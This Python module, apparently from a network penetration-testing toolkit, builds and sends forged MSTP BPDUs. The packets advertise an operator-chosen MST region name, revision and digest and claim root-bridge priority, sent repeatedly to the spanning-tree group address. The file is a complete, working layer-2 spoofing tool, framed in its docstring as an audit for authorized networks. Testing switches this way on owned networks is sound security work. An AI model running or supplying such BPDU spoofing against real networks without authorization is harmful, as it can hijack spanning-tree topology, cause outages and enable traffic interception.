"""MST region spoofing: send MSTP BPDUs that advertise a chosen MST region identity.

MSTP (IEEE 802.1Q clause 13, formerly 802.1s) groups VLANs into instances and splits the
network into regions. Switches in one region must agree on the region name, the revision
level and the configuration digest, which is a hash of the VLAN-to-instance mapping. A
switch compares the digest in each received MST BPDU with its own. A BPDU with a different
name, revision or digest marks the sender as outside the region.

This module sends MST BPDUs (version 3, type 0x02) from the operator's port, carrying the
name, revision and digest the operator gives. The audit records whether the switch under
test accepts the sender as part of its region, and whether it reports the mismatch. The
module does not compute the digest from a VLAN mapping, and does not decide whether a
region change is a finding.

Intended only for networks you own or are explicitly authorized to test.
"""

from __future__ import annotations

import struct
import threading
from collections.abc import Callable
from dataclasses import dataclass, replace
from typing import Any

from scapy.all import Ether, Raw, sendp
from scapy.packet import Packet

from macabre.attacks.bpdu_spoofing import (
    DEFAULT_PORT_ID,
    FORWARD_DELAY,
    HELLO_TIME,
    LLC_STP,
    MAX_AGE,
    MAX_PORT_ID,
    STP_MAC,
    validate_priority,
)
from macabre.attacks.common import Runner, normalize_unicast_mac, read_interface_mac, run_command

MST_VERSION = 3
MST_BPDU_TYPE = 0x02
FORMAT_SELECTOR = 0
FLAG_ROLE_DESIGNATED = 0x0C
FLAG_LEARNING = 0x10
FLAG_FORWARDING = 0x20
NAME_LENGTH = 32
DIGEST_LENGTH = 16
MAX_REVISION = 0xFFFF
MIN_INTERVAL = 0.5  # seconds


@dataclass(frozen=True)
class MstRegionSpoofingConfig:
    iface: str                          # attacker interface, on the switch port under test
    region_name: str = "MACABRE"        # MST region name, at most 32 bytes
    revision: int = 0                   # MST revision level, 0 to 65535
    digest_hex: str = "00" * DIGEST_LENGTH  # configuration digest, 16 bytes in hex (32 characters)
    root_priority: int = 0              # priority of the CIST root advertised
    root_mac: str = ""                  # CIST root MAC; empty = this interface's MAC
    bridge_priority: int = 0            # priority of the sending bridge ID
    port_id: int = DEFAULT_PORT_ID      # CIST port identifier
    count: int = 0                      # BPDUs to send; 0 = run until stopped
    interval: float = 2.0               # seconds between BPDUs
    dry_run: bool = False               # build BPDUs but do not send them

    def __post_init__(self) -> None:
        if not self.region_name or len(self.region_name.encode("utf-8")) > NAME_LENGTH:
            raise ValueError(f"The region name must be 1 to {NAME_LENGTH} bytes.")
        if not 0 <= self.revision <= MAX_REVISION:
            raise ValueError("The revision level must be between 0 and 65535.")
        try:
            digest = bytes.fromhex(self.digest_hex)
        except ValueError as exc:
            raise ValueError("The digest must be hexadecimal.") from exc
        if len(digest) != DIGEST_LENGTH:
            raise ValueError(f"The digest must be {DIGEST_LENGTH} bytes ({DIGEST_LENGTH * 2} hex characters).")
        validate_priority(self.root_priority, "Root priority")
        validate_priority(self.bridge_priority, "Bridge priority")
        if self.root_mac:
            normalize_unicast_mac(self.root_mac)
        if not 0 <= self.port_id <= MAX_PORT_ID:
            raise ValueError("Port ID must fit in 16 bits.")
        if self.count < 0:
            raise ValueError("Count cannot be negative.")
        if self.interval < MIN_INTERVAL:
            raise ValueError(f"Interval must be at least {MIN_INTERVAL} s.")


@dataclass
class MstRegionSpoofingStats:
    sender_mac: str = ""
    frames: int = 0
    status: str = ""


def _bridge_id(priority: int, mac: str) -> bytes:
    return struct.pack("!H", priority) + bytes.fromhex(normalize_unicast_mac(mac).replace(":", ""))


def mst_config_id(region_name: str, revision: int, digest: bytes) -> bytes:
    """The 51-byte MST configuration identifier: format selector, name, revision and digest."""
    name = region_name.encode("utf-8").ljust(NAME_LENGTH, b"\x00")
    return struct.pack("!B", FORMAT_SELECTOR) + name + struct.pack("!H", revision) + digest


def mst_body(
    region_name: str,
    revision: int,
    digest: bytes,
    root_priority: int,
    root_mac: str,
    bridge_priority: int,
    bridge_mac: str,
    port_id: int = DEFAULT_PORT_ID,
) -> bytes:
    """The MST BPDU that follows the LLC header, with no MSTI records.

    Layout (IEEE 802.1Q clause 13.10): the fixed header, the version 1 length (0), the version 3
    length, the MST configuration identifier, the CIST internal root path cost and bridge ID, and
    the remaining hops.
    """
    config = mst_config_id(region_name, revision, digest)
    cist = struct.pack("!I", 0) + _bridge_id(bridge_priority, bridge_mac) + struct.pack("!B", 20)
    version3_length = len(config) + len(cist)
    return (
        struct.pack("!HBBB", 0, MST_VERSION, MST_BPDU_TYPE, FLAG_ROLE_DESIGNATED | FLAG_LEARNING | FLAG_FORWARDING)
        + _bridge_id(root_priority, root_mac)            # CIST root identifier
        + struct.pack("!I", 0)                           # external root path cost
        + _bridge_id(root_priority, root_mac)            # regional root identifier
        + struct.pack("!H", port_id)                     # CIST port identifier
        + struct.pack("!HHHH", 0, MAX_AGE, HELLO_TIME, FORWARD_DELAY)
        + struct.pack("!B", 0)                           # version 1 length
        + struct.pack("!H", version3_length)             # version 3 length
        + config
        + cist
    )


def build_mst_frame(
    sender_mac: str,
    region_name: str,
    revision: int,
    digest: bytes,
    root_priority: int = 0,
    root_mac: str = "",
    bridge_priority: int = 0,
    port_id: int = DEFAULT_PORT_ID,
) -> Packet:
    """MST BPDU from `sender_mac` to the STP group address, with an 802.3 length field."""
    sender = normalize_unicast_mac(sender_mac)
    body = mst_body(
        region_name,
        revision,
        digest,
        root_priority,
        root_mac or sender,
        bridge_priority,
        sender,
        port_id,
    )
    payload = LLC_STP + body
    return Ether(src=sender, dst=STP_MAC, type=len(payload)) / Raw(payload)


def run_mst_region_spoofing(
    config: MstRegionSpoofingConfig,
    stop_event: threading.Event,
    on_progress: Callable[[MstRegionSpoofingStats], None],
    run: Runner | None = None,
    send: Callable[..., Any] | None = None,
) -> MstRegionSpoofingStats:
    """Send MST BPDUs with the chosen region identity until `count` or `stop_event`."""
    run = run or run_command
    send = send or sendp

    if config.dry_run:
        stats = MstRegionSpoofingStats(
            status=(
                f"Dry run: would send MST BPDUs for region '{config.region_name}', revision "
                f"{config.revision}, to {STP_MAC}. Nothing sent."
            ),
        )
        on_progress(replace(stats))
        return stats

    sender_mac = read_interface_mac(config.iface, run)
    root_mac = normalize_unicast_mac(config.root_mac) if config.root_mac else sender_mac
    digest = bytes.fromhex(config.digest_hex)
    stats = MstRegionSpoofingStats(sender_mac=sender_mac)
    while not stop_event.is_set() and (config.count == 0 or stats.frames < config.count):
        frame = build_mst_frame(
            sender_mac,
            config.region_name,
            config.revision,
            digest,
            root_priority=config.root_priority,
            root_mac=root_mac,
            bridge_priority=config.bridge_priority,
            port_id=config.port_id,
        )
        send(frame, iface=config.iface, verbose=False)
        stats.frames += 1
        on_progress(replace(stats))
        stop_event.wait(config.interval)
    return stats
